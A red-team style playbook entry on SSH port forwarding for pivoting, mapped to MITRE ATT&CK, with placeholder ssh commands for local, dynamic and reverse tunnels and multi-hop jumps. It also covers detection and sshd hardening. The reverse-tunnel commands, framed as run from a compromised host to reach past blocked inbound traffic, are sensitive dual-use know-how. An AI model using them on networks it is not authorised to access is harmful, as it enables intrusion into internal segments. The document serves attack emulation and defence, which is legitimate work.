---
id: PIV-SSH-FORWARDING
title: "SSH Port Forwarding (Local / Remote / Dynamic)"
category: tunneling-pivoting
attack: ["T1572", "T1021.004", "T1090.001"]
platforms: ["linux", "windows", "macos", "network"]
tags: ["ssh", "port-forwarding", "socks", "tunneling"]
tools: ["ssh", "openssh"]
risk: medium
---
# SSH Port Forwarding (Local / Remote / Dynamic)

> **ATT&CK:** T1572, T1021.004, T1090.001 · **Category:** Tunneling & Pivoting · **Platforms:** linux, windows, macos, network · **OPSEC risk:** medium

## Overview

Native OpenSSH forwarding is the workhorse pivot: -L (local) binds a port on your box that tunnels to a host reachable from the SSH server, -R (remote) opens a port on the far side to reach back to you (useful when inbound to the pivot is filtered), and -D (dynamic) stands up a SOCKS proxy you can chain tools through. You use it the moment you have SSH creds or a key on a dual-homed host and need to reach a segment you can't route to directly. It needs no uploaded tooling, so it is often the quietest option on a Linux estate.

## Commands

```bash
# Local forward: reach TARGET:RPORT (behind PIVOT) via your localhost:LPORT. -N = no shell.
ssh -L 127.0.0.1:<LPORT>:<TARGET>:<RPORT> <USER>@<PIVOT> -N
# Dynamic SOCKS proxy on localhost:LPORT; point proxychains at it to route many tools into the network.
ssh -D <LPORT> -N -f <USER>@<PIVOT>
# Remote forward: from a compromised host, expose an internal TARGET service out to your box (LHOST) when inbound is blocked.
ssh -R <RPORT>:<TARGET>:<RTARGETPORT> <USER>@<LHOST> -N
# Remote dynamic SOCKS (OpenSSH >= 7.6): gives you a SOCKS proxy on LHOST that egresses into the target network.
ssh -R 1080 <USER>@<LHOST> -N
# ProxyJump: chain multiple hops transparently without nesting tunnels by hand.
ssh -J <USER>@<PIVOT1>,<USER>@<PIVOT2> <USER>@<TARGET>
# Bind the remote-forwarded port on all interfaces (requires GatewayPorts yes in the SSH server's sshd_config).
ssh -R 0.0.0.0:<RPORT>:<TARGET>:<RTARGETPORT> <USER>@<LHOST> -N
```

## Detection & OPSEC

Every session authenticates to sshd and is logged: Linux /var/log/auth.log or /var/log/secure and journald record 'Accepted publickey/password' with source IP; set LogLevel VERBOSE to also capture channel/forwarding detail. Zeek ssh.log and NetFlow expose long-lived SSH sessions, and -R reverse tunnels create anomalous *outbound* SSH from an internal host to an external IP. EDR sees the ssh process command line with -L/-R/-D flags and multiple locally bound listener ports. Traffic to internal targets appears to originate from the pivot, producing a one-host-to-many fan-out pattern in IDS.

## Remediation

Restrict SSH egress at the perimeter so internal hosts can only SSH to approved bastions, which kills most -R reverse tunnels. On hosts that don't need it, set AllowTcpForwarding no, AllowAgentForwarding no, GatewayPorts no and PermitTunnel no in sshd_config, and constrain sessions with Match blocks / ForceCommand. Enforce key-based auth plus MFA, set sshd LogLevel VERBOSE, and alert on ssh invocations carrying forwarding flags and on internal hosts opening outbound SSH. Audit authorized_keys files for unexpected keys that enable persistent forwarding, and segment networks so a single pivot cannot reach the whole estate.

## References

- https://attack.mitre.org/techniques/T1572/
- https://attack.mitre.org/techniques/T1021/004/
- https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding

